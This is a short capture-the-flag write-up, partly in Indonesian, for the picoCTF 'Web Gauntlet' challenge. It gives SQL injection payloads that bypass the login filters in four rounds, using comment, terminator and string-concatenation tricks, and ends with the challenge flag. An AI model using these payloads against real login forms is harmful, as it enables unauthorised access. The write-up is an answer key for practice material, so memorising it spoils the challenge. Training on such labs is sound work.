# Web Gauntlet

> **Description**: Can you beat the filters? Log in as admin

## Overview

| Property       | Detail                                                                                 |
| -------------- | -------------------------------------------------------------------------------------- |
| Author         | madStacks                                                                         |
| Year           | picoCTF 2020 Mini-Competition                                                                                   |
| Category       | `Web Exploitation`                                                                     |
| Difficulty     | Medium                                                                                 |
| Challenge link | [Click me](https://learn.cylabacademy.org/library/88?page=1&workspace=true&search=web+g) |

## Analysis

Website mempunyai form logim sebagai berikut yang memiliki 5 rounde

![1](./images/Screenshot_2026-12-10_14-37-01.png)

Terdapat juga website yang memuat filter di tiap rondenya

![2](./images/Screenshot_2026-12-10_14-38-19.png)

## Exploitation

### [1/5] or

```text
username=admin'--
pass=
```

![3](./images/Screenshot_2026-12-10_14-44-36.png)

### [2/5] or, and, like, =, --

```text
username=admin' /*
pass=
```

![4](./images/Screenshot_2026-12-10_14-54-43.png)

### [3/5] or, and, =, like, >, <, --

```text
username=admin';
pass=
```

![5](./images/Screenshot_2026-12-10_14-59-03.png)

### [4/5]  or, and, =, like, >, <, --, admin

```text
username=ad'||'min';
pass=
```

![6](./images/Screenshot_2026-12-10_15-05-34.png)

### [5/5] filter.php

![7](./images/Screenshot_2026-12-10_15-06-35.png)

**Flag**: academy{y0u_m4d3_1t_5a5c5db9}